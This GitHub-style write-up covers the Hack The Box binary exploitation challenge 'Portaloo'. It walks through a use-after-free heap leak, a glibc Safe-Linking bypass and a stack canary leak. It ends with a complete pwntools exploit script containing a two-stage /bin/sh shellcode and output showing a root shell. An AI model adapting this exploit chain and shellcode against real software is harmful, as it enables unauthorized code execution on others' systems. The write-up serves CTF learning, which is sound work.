<div align="center">
 
<img src="https://capsule-render.vercel.app/api?type=waving&color=0:000000,50:0a1a0a,100:00ff41&height=160&section=header&text=Portaloo&fontSize=42&fontColor=00ff41&animation=fadeIn&fontAlignY=38&desc=Hack%20The%20Box%20%7C%20Binary%20Exploitation%20Write-up&descAlignY=60&descColor=ffffff" width="100%" alt="Portaloo"/>
 
![Platform](https://img.shields.io/badge/Platform-Hack%20The%20Box-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![Category](https://img.shields.io/badge/Category-Pwn%20%2F%20Binary%20Exploitation-be123c?style=for-the-badge)
![Arch](https://img.shields.io/badge/Architecture-Linux%20x86--64-0078D6?style=for-the-badge&logo=linux&logoColor=white)
![Status](https://img.shields.io/badge/Status-Local%20Exploit%20Verified-00c853?style=for-the-badge)
 
![Heap](https://img.shields.io/badge/-Heap%20Exploitation-2563eb?style=flat-square)
![UAF](https://img.shields.io/badge/-Use--After--Free-d97706?style=flat-square)
![SafeLinking](https://img.shields.io/badge/-Safe--Linking%20Bypass-7c3aed?style=flat-square)
![Canary](https://img.shields.io/badge/-Stack%20Canary%20Leak-ff003c?style=flat-square)
![Shellcode](https://img.shields.io/badge/-Shellcode%20Execution-0ea5e9?style=flat-square)
 
**Author:** MD.Munna ([MR-R00TX](https://github.com/MR-R00TX)) · *Trust nothing. Verify everything.*
 
</div>
 
---
 
> ⚠️ **Verification note:** Root shell execution was confirmed **locally**. Exploitation against the listed remote HTB instance has **not** been independently re-confirmed, since remote instance IPs/ports are ephemeral per-session. Treat the remote `HOST`/`PORT` below as an example, not a live target.
 
## 📋 Challenge Overview
 
| | |
|---|---|
| **Challenge** | Portaloo |
| **Category** | Pwn / Binary Exploitation |
| **Architecture** | Linux x86-64 |
| **Platform** | Hack The Box |
| **Status** | 🟢 Local exploitation verified |
 
**Portaloo** is a heap-exploitation challenge chaining a **Use-After-Free**, a **glibc Safe-Linking** pointer leak, and a **stack canary disclosure** into a classic stack-based buffer overflow — ultimately redirecting execution to shellcode for full code execution.
 
## 🧬 Exploit Chain
 
```mermaid
graph TD
    A[📜 Binary Enumeration] --> B[🧱 Heap Allocation Analysis]
    B --> C[🗑️ Use-After-Free Trigger]
    C --> D[🔓 Safe-Linking Pointer Leak]
    D --> E[🧮 Heap Address Recovery]
    E --> F[🥠 Stack Canary Leak]
    F --> G[🛠️ Stage-1 Loader Install]
    G --> H[💣 Stack Overflow + Canary Restore]
    H --> I[🎯 Redirect to Controlled Heap]
    I --> J[🐚 Stage-2 Shellcode]
    J --> K[👑 Root Shell]
 
    style A fill:#1e293b,stroke:#00ff41,color:#fff
    style B fill:#1e293b,stroke:#00ff41,color:#fff
    style C fill:#450a0a,stroke:#ff003c,color:#fff
    style D fill:#450a0a,stroke:#ff003c,color:#fff
    style E fill:#1e293b,stroke:#0ea5e9,color:#fff
    style F fill:#3f2d00,stroke:#f59e0b,color:#fff
    style G fill:#1e293b,stroke:#7c3aed,color:#fff
    style H fill:#450a0a,stroke:#ff003c,color:#fff
    style I fill:#1e293b,stroke:#0ea5e9,color:#fff
    style J fill:#052e16,stroke:#00c853,color:#fff
    style K fill:#052e16,stroke:#ffd700,color:#fff
```
 
---
 
## 🔎 1. Initial Enumeration
 
Inspect the binary and its protections:
 
```bash
file portaloo
checksec --file=portaloo
strings -tx portaloo
```
 
**Application menu:**
 
```text
1. Create Portal
2. Destroy Portal
3. Upgrade Portal
4. Peek into the Void
5. Step into the portal
```
 
**Relevant strings:**
 
```text
Insert portal number:
Allocated portal %d
Portal %d destroyed successfully!
Enter data:
Coordinate: %d ---- Data: %.*s
Amazing option choosing
Any last words:
```
 
These strings mapped out the vulnerable input paths and the memory-management surface.
 
---
 
## 🧱 2. Heap Analysis
 
Understanding how `portal` objects are allocated and freed, under GDB:
 
```bash
gdb ./portaloo
```
 
```gdb
disassemble create_portal
```
 
Consecutive portal chunks were separated by `0x30` bytes:
 
```text
Portal 0: 0x57221af0a2a0
Portal 1: 0x57221af0a2d0
```
 
After freeing both portals, the **`Peek into the Void`** option leaked freed heap memory — a classic **Use-After-Free read**.
 
### 🔓 Safe-Linking Leak
 
Modern glibc "Safe-Linking" obfuscates the `fd`/`bk` free-list pointers via an XOR with a shifted version of the pointer itself. It's decoded with a small fixed-point loop:
 
```python
encoded = u64(raw[:8].ljust(8, b'\x00'))
 
heap = encoded
for _ in range(6):
    heap = encoded ^ (heap >> 12)
 
assert heap & 0xfff == 0x2a0
```
 
This recovers a reliable **heap base address** for later stages.
 
---
 
## 🥠 3. Stack Canary Leak
 
The **`Step into the portal`** option exposed a partial-overwrite read primitive.
 
Send a controlled, canary-adjacent input:
 
```python
p.send(b'A' * 72 + b'B')
```
 
Recover the canary from the echoed output — note the canary's **first byte is always `0x00`**, so it must be restored manually:
 
```python
canary = u64(b'\x00' + tail[73:80])
```
 
```text
Stack Canary: 0x85a7c3a433a04200
```
 
---
 
## 🛠️ 4. Exploitation Strategy
 
| Step | Action |
|:-:|---|
| 1 | Allocate two portal objects |
| 2 | Free both portal objects |
| 3 | Trigger the heap disclosure (UAF read) |
| 4 | Decode the Safe-Linking pointer → heap address |
| 5 | Install the stage-1 loader |
| 6 | Leak the stack canary |
| 7 | Restore the canary in the overflow payload |
| 8 | Redirect execution to the controlled heap address |
| 9 | Deliver stage-2 shellcode |
| 10 | Obtain command execution |
 
### 💣 Stack Payload
 
```python
payload = (
    b'A' * 72 +
    p64(canary) +
    b'B' * 8 +
    p64(heap) +
    b'C' * 8
)
 
assert len(payload) == 104
```
 
### 🧩 Stage 1 — Loader
 
```python
loader = bytes.fromhex(
    '31c0'
    '31ff'
    '31d2'
    '488d3506000000'
    'b240'
    '0f05'
    'ffe6'
)
 
p.send(loader.ljust(21, b'\x90'))
```
 
### 🐚 Stage 2 — Shellcode
 
```python
shellcode = bytes.fromhex(
    '4831f6'
    '56'
    '48bf2f62696e2f2f7368'
    '57'
    '545f'
    'b03b'
    '99'
    '0f05'
)
 
p.send(shellcode.ljust(64, b'\x90'))
```
 
---
 
## 🧰 5. Full Python Exploit
 
```bash
nano exploit.py
```
 
```python
#!/usr/bin/env python3
 
from pwn import *
import sys
import time
 
context.arch = 'amd64'
context.log_level = 'info'
 
HOST = '154.57.164.69'   # example — replace with your live instance
PORT = 33507              # example — replace with your live instance
 
REMOTE = 'REMOTE' in sys.argv[1:]
 
if REMOTE:
    log.info(f'Connecting to {HOST}:{PORT}')
    p = remote(HOST, PORT)
else:
    log.info('Starting local process')
    p = process('./portaloo')
 
 
def choose(option):
    p.sendline(str(option).encode())
 
 
def portal(action, index):
    choose(action)
    p.recvuntil(b'Insert portal number:')
    p.sendline(str(index).encode())
    p.recvuntil(b'> ')
 
 
try:
    p.recvuntil(b'> ')
 
    # Heap allocation
    portal(1, 0)
    portal(1, 1)
 
    log.info('Two portals allocated')
 
    # Free portals
    portal(2, 0)
    portal(2, 1)
 
    log.info('Both portals freed')
 
    # Heap leak
    choose(4)
    out = p.recvuntil(b'> ')
 
    marker = b'Coordinate: 1 ---- Data: '
    assert marker in out
 
    raw = out.split(marker, 1)[1]
    raw = raw.split(b'\n', 1)[0]
 
    encoded = u64(raw[:8].ljust(8, b'\x00'))
 
    heap = encoded
    for _ in range(6):
        heap = encoded ^ (heap >> 12)
 
    assert heap & 0xfff == 0x2a0
 
    log.success(f'Heap: {hex(heap)}')
 
    # Install stage-1 loader
    choose(3)
 
    p.recvuntil(b'Insert portal number:')
    p.sendline(b'0')
 
    p.recvuntil(b'Enter data:')
 
    loader = bytes.fromhex(
        '31c0'
        '31ff'
        '31d2'
        '488d3506000000'
        'b240'
        '0f05'
        'ffe6'
    )
 
    p.send(loader.ljust(21, b'\x90'))
    p.recvuntil(b'> ')
 
    # Stack canary leak
    choose(5)
    p.recvuntil(b'> ')
 
    p.send(b'A' * 72 + b'B')
 
    data = p.recvuntil(b'Any last words:')
 
    prefix = b'[!] Amazing option choosing '
    assert prefix in data
 
    tail = data.split(prefix, 1)[1]
 
    assert tail.startswith(b'A' * 72 + b'B')
 
    canary = u64(b'\x00' + tail[73:80])
 
    log.success(f'Canary: {hex(canary)}')
 
    # Stack overflow
    payload = (
        b'A' * 72 +
        p64(canary) +
        b'B' * 8 +
        p64(heap) +
        b'C' * 8
    )
 
    assert len(payload) == 104
 
    p.send(payload)
    time.sleep(0.2)
 
    # Stage-2 shellcode
    shellcode = bytes.fromhex(
        '4831f6'
        '56'
        '48bf2f62696e2f2f7368'
        '57'
        '545f'
        'b03b'
        '99'
        '0f05'
    )
 
    p.send(shellcode.ljust(64, b'\x90'))
 
    log.success('Exploit payload sent')
 
    p.interactive()
 
except EOFError:
    log.failure('Connection closed')
 
except Exception as e:
    log.failure(str(e))
    raise
 
finally:
    p.close()
```
 
---
 
## ▶️ 6. Running the Exploit
 
**Local:**
 
```bash
python3 exploit.py
```
 
**Remote:**
 
```bash
python3 exploit.py REMOTE
```
 
Expected connection banner:
 
```text
[*] Connecting to 154.57.164.69:33507
```
 
---
 
## ✅ 7. Verification
 
After a successful run:
 
```bash
id
whoami
pwd
ls -la
```
 
**Local verification:**
 
```text
uid=0(root) gid=0(root) groups=0(root)
```
 
> 🟡 Root shell execution was verified **locally only**. Treat remote success as unconfirmed until re-run against a live instance.
 
---
 
## 🛡️ 8. Key Takeaways
 
| # | Takeaway |
|:-:|---|
| 1 | Understand heap allocation/deallocation before touching exploitation primitives. |
| 2 | Use-After-Free bugs often hide behind an innocuous "peek" or "view" feature. |
| 3 | glibc Safe-Linking is a mitigation, not a wall — it's reversible with the pointer itself. |
| 4 | Stack canaries can be recovered through partial-overwrite / off-by-one read primitives. |
| 5 | Canary byte 0 is always null — remember to restore it manually when leaking. |
| 6 | Build overflow payloads precisely — length and field order both matter. |
| 7 | Redirecting execution to attacker-controlled heap memory is a reliable pivot for shellcode. |
| 8 | Real exploits chain multiple *individually survivable* bugs into one fatal path. |
 
---
 
## 🏁 Conclusion
 
**Portaloo** is a tight, multi-primitive heap-exploitation challenge: a UAF read becomes a Safe-Linking bypass, a second read becomes a canary leak, and both combine into a clean, canary-respecting stack overflow that redirects execution straight to shellcode.
 
<div align="center">
 
**🟢 Local root shell achieved — remote re-verification pending.**
 
</div>
 
---
 
<div align="center">
 
**Author:** MD.Munna — **MR-R00TX**
🎯 Focus: Binary Exploitation · Red Teaming · CTF · Penetration Testing
 
[![GitHub](https://img.shields.io/badge/GitHub-MR--R00TX-181717?style=for-the-badge&logo=github)](https://github.com/MR-R00TX)
[![HTB](https://img.shields.io/badge/Hack%20The%20Box-Profile-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)](https://app.hackthebox.com/)
 
*"Trust nothing. Verify everything."*
 
<img src="https://capsule-render.vercel.app/api?type=waving&color=0:00ff41,50:0a1a0a,100:000000&height=90&section=footer" width="100%" alt=""/>
 
</div>
 
